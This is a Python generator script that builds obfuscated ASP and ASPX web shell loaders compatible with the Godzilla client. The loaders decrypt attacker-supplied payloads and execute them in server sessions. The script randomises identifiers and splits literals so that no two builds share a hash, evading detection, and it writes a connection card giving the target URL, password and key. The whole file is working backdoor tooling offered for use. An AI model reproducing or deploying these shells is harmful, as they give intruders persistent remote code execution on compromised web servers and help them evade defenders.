#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
gen_shells.py — build a Godzilla v4.0.1-compatible ASP + ASPX shell pair.

The generated loaders speak the stock Godzilla protocols:
  * ASP  : AspDynamicPayload  / ASP_XOR_BASE64
  * ASPX : CShapDynamicPayload / CSHAP_AES_BASE64

The functional payload is never placed in the file.  The Godzilla client
plants it into the server-side Session on the first request (ASP: payload.asp
text, ASPX: payload.dll assembly loaded from memory), exactly like the stock
templates.  Everything that is generated is a loader.

Per build the script randomises identifiers, splits literals and recomputes
the response markers, so no two builds share a hash.

Usage:
  python3 gen_shells.py                    # build with the documented defaults
  python3 gen_shells.py --random           # random pass/key/identifiers
  python3 gen_shells.py --asp-pass a1b2 --asp-key 'K...' \
                        --aspx-pass c3d4 --aspx-key 'S...'
"""

import argparse
import base64
import datetime
import hashlib
import json
import os
import random
import re
import sys

HERE = os.path.dirname(os.path.abspath(__file__))

DEFAULT_ASP_PASS = "z7Kq"
DEFAULT_ASP_KEY = "V9mK2pQ4sT7wY1cR"      # xor key, ASCII, any length
DEFAULT_ASPX_PASS = "m3Xz"
DEFAULT_ASPX_KEY = "G5kQ7mZ2xV9pL4sT"     # AES key, ASCII, 16/24/32 bytes

NAME_POOL = [
    "cfg", "tok", "mark", "buf", "rdr", "wrk", "nod", "itm", "stm", "snk",
    "frm", "stg", "prb", "cch", "slt", "glb", "vec", "tmp", "opt", "hnd",
    "seg", "lne", "box", "map", "key2", "src", "dst", "run2", "ptr", "tab",
]


def md5hex(s: str) -> str:
    return hashlib.md5(s.encode("utf-8")).hexdigest()


def b64(s: str) -> str:
    return base64.b64encode(s.encode("ascii")).decode("ascii")


def derive_shell_key(user_key: str) -> str:
    """Godzilla derives the wire key as md5(user_key)[:16].

    The GUI passes the raw 密钥 to Cryption.generate(pass, key); every
    cryption computes md5(key).substring(0,16) and writes *that* into the
    shell.  At connect time ShellEntity.getSecretKeyX() performs the same
    derivation.  The user therefore enters the raw key in the client.
    """
    return md5hex(user_key)[:16]


def split_lit(s: str, rng: random.Random, n: int = 2):
    """Split an ASCII literal into n pieces (empty padding if too short)."""
    if n <= 1:
        return [s]
    if len(s) <= 1:
        return [s] + [""] * (n - 1)
    n = max(1, min(n, len(s)))
    cuts = sorted(rng.sample(range(1, len(s)), n - 1)) if n > 1 else []
    out, prev = [], 0
    for c in cuts:
        out.append(s[prev:c])
        prev = c
    out.append(s[prev:])
    return [p for p in out if p]


def pick_names(rng: random.Random, n: int):
    pool = NAME_POOL[:]
    rng.shuffle(pool)
    names = pool[:n]
    i = 0
    while len(names) < n:
        names.append("v%s%02d" % (rng.choice("abcdfghjkmnpqrstvwxz"), i))
        i += 1
    return names


def csharp_lit_parts(value: str, rng: random.Random, n: int = 2) -> str:
    return "+".join('"%s"' % p for p in split_lit(value, rng, n))


def vb_lit_parts(value: str, rng: random.Random, n: int = 2) -> str:
    return "&".join('"%s"' % p for p in split_lit(value, rng, n))


# --------------------------------------------------------------------------
# ASPX (C#) loader.  No whitespace outside the <% %> block (would be output).
# --------------------------------------------------------------------------
CS_TEMPLATE = r'''<%@ Page Language="C#" EnableSessionState="True"%><%try{
// @TAG@
string @K@="@K1@"+"@K2@";
string @P@="@P1@"+"@P2@";
string @S@="@S1@"+"@S2@";
string @J@="@JUNK@";
byte[] @KB@=System.Text.Encoding.ASCII.GetBytes(@K@);
System.Type @TA@=System.Type.GetType(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("@B64ASM@")));
System.Security.Cryptography.SymmetricAlgorithm @ALG@=(System.Security.Cryptography.SymmetricAlgorithm)System.Type.GetType(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("@B64RIJ@"))).GetConstructor(new System.Type[0]).Invoke(new object[0]);
byte[] @D@=System.Convert.FromBase64String(System.Convert.ToString(Context.Request[@P@]));
@D@=@ALG@.CreateDecryptor(@KB@,@KB@).TransformFinalBlock(@D@,0,@D@.Length);
if(Context.Session[@S@]==null){
Context.Session[@S@]=@TA@.GetMethod(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("@B64LOAD@")),new System.Type[]{typeof(byte[])}).Invoke(null,new object[]{@D@});
}else{
object @O@=@TA@.GetMethod(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("@B64CI@")),new System.Type[]{typeof(string)}).Invoke(Context.Session[@S@],new object[]{System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("@B64LY@"))});
System.IO.MemoryStream @MS@=new System.IO.MemoryStream();
@O@.Equals(Context);
@O@.Equals(@MS@);
@O@.Equals(@D@);
@O@.ToString();
byte[] @R@=@MS@.ToArray();
Context.Response.Write("@ML1@"+"@ML2@");
Context.Response.Write(System.Convert.ToBase64String(@ALG@.CreateEncryptor(@KB@,@KB@).TransformFinalBlock(@R@,0,@R@.Length)));
Context.Response.Write("@MR1@"+"@MR2@");
}
if(@J@.Length<0){Context.Response.Write("");}
}catch(System.Exception){}%>'''


# --------------------------------------------------------------------------
# ASP (VBScript) loader.  Mirrors the stock ASP_XOR_BASE64 template.
# --------------------------------------------------------------------------
ASP_TEMPLATE = r'''<%
' @TAG@
Dim @KV@,@SKV@,@PV@,@CV@,@RV@
Function @B64F@(ByVal @BA@)
    Dim @BX@,@BY@
    Set @BX@=CreateObject("@MSA@"&"@MSB@")
    Set @BY@=@BX@.CreateElement("@ELA@"&"@ELB@")
    @BY@.dataType="@DTA@"&"@DTB@"
    @BY@.text=@BA@
    @B64F@=@BY@.nodeTypedValue
    Set @BY@=Nothing
    Set @BX@=Nothing
End Function
Function @XORF@(@XA@,@XB@)
    Dim @XN@,@XI@,@XK@,@XS@
    @XK@=Len(@KV@)
    Set @XS@=CreateObject("@ADA@"&"@ADB@")
    @XS@.CharSet="@CSA@"&"@CSB@"
    @XS@.Type=2
    @XS@.Open
    If IsArray(@XA@) Then
        @XN@=UBound(@XA@)+1
        For @XI@=1 To @XN@
            @XS@.WriteText ChrW(AscB(MidB(@XA@,@XI@,1)) Xor Asc(Mid(@KV@,(@XI@ Mod @XK@)+1,1)))
        Next
    End If
    @XS@.Position=0
    If @XB@ Then
        @XS@.Type=1
        @XORF@=@XS@.Read()
    Else
        @XORF@=@XS@.ReadText()
    End If
    Set @XS@=Nothing
End Function
Function @DCF@(@DA@)
    @DCF@=@DA@
End Function
    @KV@="@K1@"&"@K2@"
    @SKV@="@S1@"&"@S2@"
    @PV@="@P1@"&"@P2@"
    @CV@=Request.Form(@PV@)
    If Len(@CV@)>0 Then
        If IsEmpty(Session(@SKV@)) Then
            Session(@SKV@)=@XORF@(@B64F@(@CV@),False)
            Response.End
        Else
            @CV@=@XORF@(@B64F@(@CV@),True)
            @RV@=Session(@SKV@)
            Execute(@RV@)
            @RV@=run(@CV@)
            Response.Write("@ML1@"&"@ML2@")
            If Not IsEmpty(@RV@) Then
                Response.Write Base64Encode(@XORF@(@RV@,True))
            End If
            Response.Write("@MR1@"&"@MR2@")
        End If
    End If
%>'''


def render_cs(aspx_pass, aspx_user_key, rng):
    shell_key = derive_shell_key(aspx_user_key)
    md5 = md5hex(aspx_pass + shell_key)
    left, right = md5[:16].upper(), md5[16:].upper()
    n = pick_names(rng, 12)
    (K, P, S, J, KB, TA, ALG, D, LM, O, MS, R) = n
    ml = split_lit(left, rng, 2)
    mr = split_lit(right, rng, 2)
    tag = "".join(rng.choice("0123456789abcdef") for _ in range(12))
    junk = "".join(rng.choice("0123456789abcdef") for _ in range(12))
    kp = split_lit(shell_key, rng, 2)
    pp = split_lit(aspx_pass, rng, 2)
    sp = split_lit("asx_s_" + md5[:6], rng, 2)
    repl = {
        "@TAG@": tag, "@JUNK@": junk,
        "@K@": K, "@P@": P, "@S@": S, "@J@": J, "@KB@": KB,
        "@TA@": TA, "@ALG@": ALG, "@D@": D, "@LM@": LM,
        "@O@": O, "@MS@": MS, "@R@": R,
        "@K1@": kp[0], "@K2@": kp[1],
        "@P1@": pp[0], "@P2@": pp[1],
        "@S1@": sp[0], "@S2@": sp[1],
        "@B64ASM@": b64("System.Reflection.Assembly, mscorlib"),
        "@B64RIJ@": b64("System.Security.Cryptography.RijndaelManaged, mscorlib"),
        "@B64LOAD@": b64("Load"),
        "@B64CI@": b64("CreateInstance"),
        "@B64LY@": b64("LY"),
        "@ML1@": ml[0], "@ML2@": ml[1],
        "@MR1@": mr[0], "@MR2@": mr[1],
    }
    out = CS_TEMPLATE
    for k, v in repl.items():
        out = out.replace(k, v)
    return out, left, right


def render_asp(asp_pass, asp_user_key, rng):
    shell_key = derive_shell_key(asp_user_key)
    md5 = md5hex(asp_pass + shell_key)
    left, right = md5[:6], md5[20:26]
    n = pick_names(rng, 18)
    (KV, SKV, PV, CV, RV, B64F, XORF, DCF, BA, XA, XB, XN, XI, XK, XS, DA, BX, BY) = n
    ml = split_lit(left, rng, 2)
    mr = split_lit(right, rng, 2)
    tag = "".join(rng.choice("0123456789abcdef") for _ in range(12))
    key_parts = split_lit(shell_key, rng, 2)
    pass_parts = split_lit(asp_pass, rng, 2)
    sess = "asp_s_" + md5[:6]
    sp = split_lit(sess, rng, 2)
    repl = {
        "@TAG@": tag,
        "@KV@": KV, "@SKV@": SKV, "@PV@": PV, "@CV@": CV, "@RV@": RV,
        "@B64F@": B64F, "@XORF@": XORF, "@DCF@": DCF,
        "@BA@": BA, "@XA@": XA, "@XB@": XB,
        "@XN@": XN, "@XI@": XI, "@XK@": XK, "@XS@": XS, "@DA@": DA,
        "@BX@": BX, "@BY@": BY,
        "@K1@": key_parts[0], "@K2@": key_parts[1],
        "@P1@": pass_parts[0], "@P2@": pass_parts[1],
        "@S1@": sp[0], "@S2@": sp[1],
        "@MSA@": "Msxml", "@MSB@": "2.DOMDocument.3.0",
        "@ELA@": "base", "@ELB@": "64",
        "@DTA@": "bin.", "@DTB@": "base64",
        "@ADA@": "ADO", "@ADB@": "DB.Stream",
        "@CSA@": "iso-", "@CSB@": "8859-1",
        "@ML1@": ml[0], "@ML2@": ml[1],
        "@MR1@": mr[0], "@MR2@": mr[1],
    }
    out = ASP_TEMPLATE
    for k, v in repl.items():
        out = out.replace(k, v)
    return out, left, right


def validate(pass_name, key, kind):
    if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]{0,31}", pass_name):
        raise SystemExit("[!] pass/%s must be a simple form-field name" % kind)
    try:
        key_bytes = key.encode("ascii")
    except UnicodeEncodeError:
        raise SystemExit("[!] key/%s must be ASCII" % kind)
    if len(key_bytes) < 1:
        raise SystemExit("[!] key/%s must not be empty" % kind)
    if len(key_bytes) < 8:
        print("[!] warning: raw %s key shorter than 8 bytes (low entropy)" % kind,
              file=sys.stderr)
    # The wire key is always md5(user_key)[:16], so ASPX AES stays AES-128
    # regardless of the raw key length.


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--asp-pass", default=DEFAULT_ASP_PASS)
    ap.add_argument("--asp-key", default=DEFAULT_ASP_KEY)
    ap.add_argument("--aspx-pass", default=DEFAULT_ASPX_PASS)
    ap.add_argument("--aspx-key", default=DEFAULT_ASPX_KEY)
    ap.add_argument("--out", default=HERE)
    ap.add_argument("--seed", type=int, default=None)
    ap.add_argument("--random", action="store_true", help="random pass/key")
    args = ap.parse_args()

    rng = random.Random(args.seed)
    if args.random:
        alphabet = "ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnpqrstuvwxyz23456789"
        args.asp_pass = "".join(rng.choice(alphabet) for _ in range(4))
        args.asp_key = "".join(rng.choice(alphabet) for _ in range(16))
        args.aspx_pass = "".join(rng.choice(alphabet) for _ in range(4))
        args.aspx_key = "".join(rng.choice(alphabet) for _ in range(16))

    validate(args.asp_pass, args.asp_key, "asp")
    validate(args.aspx_pass, args.aspx_key, "aspx")

    os.makedirs(args.out, exist_ok=True)
    aspx_code, aspx_l, aspx_r = render_cs(args.aspx_pass, args.aspx_key, rng)
    asp_code, asp_l, asp_r = render_asp(args.asp_pass, args.asp_key, rng)

    for name, code in (("shell.aspx", aspx_code), ("shell.asp", asp_code)):
        left = re.findall(r"@[A-Z0-9_]+@", code)
        if left:
            raise SystemExit("[!] unresolved placeholders in %s: %s" % (name, left))
        with open(os.path.join(args.out, name), "w", encoding="utf-8", newline="") as f:
            f.write(code)

    meta = {
        "generated_at": datetime.datetime.now().isoformat(timespec="seconds"),
        "asp": {
            "file": "shell.asp",
            "pass": args.asp_pass,
            "key": args.asp_key,
            "shell_key": derive_shell_key(args.asp_key),
            "session": "asp_s_" + md5hex(args.asp_pass + derive_shell_key(args.asp_key))[:6],
            "markers": {"left": asp_l, "right": asp_r},
            "payload": "AspDynamicPayload",
            "cryption": "ASP_XOR_BASE64",
        },
        "aspx": {
            "file": "shell.aspx",
            "pass": args.aspx_pass,
            "key": args.aspx_key,
            "shell_key": derive_shell_key(args.aspx_key),
            "session": "asx_s_" + md5hex(args.aspx_pass + derive_shell_key(args.aspx_key))[:6],
            "markers": {"left": aspx_l, "right": aspx_r},
            "payload": "CShapDynamicPayload",
            "cryption": "CSHAP_AES_BASE64",
        },
    }
    for item in meta.values():
        if isinstance(item, dict) and "file" in item:
            p = os.path.join(args.out, item["file"])
            item["sha256"] = hashlib.sha256(open(p, "rb").read()).hexdigest()
            item["size"] = os.path.getsize(p)

    with open(os.path.join(args.out, "build.json"), "w", encoding="utf-8") as f:
        json.dump(meta, f, indent=2, ensure_ascii=False)

    card = []
    for kind in ("aspx", "asp"):
        m = meta[kind]
        card.append("[%s] %s" % (kind.upper(), m["file"]))
        card.append("  目标      : http://<host>/%s" % m["file"])
        card.append("  密码      : %s" % m["pass"])
        card.append("  密钥      : %s" % m["key"])
        card.append("  文件内 key: %s  (md5(密钥)[:16], 不要填这个)" % m["shell_key"])
        card.append("  有效载荷  : %s" % m["payload"])
        card.append("  加密器    : %s" % m["cryption"])
        card.append("  markers   : %s / %s" % (m["markers"]["left"], m["markers"]["right"]))
        card.append("  sha256    : %s" % m["sha256"])
        card.append("")
    text = "\n".join(card)
    with open(os.path.join(args.out, "connection-card.txt"), "w", encoding="utf-8") as f:
        f.write(text)
    print(text)


if __name__ == "__main__":
    main()
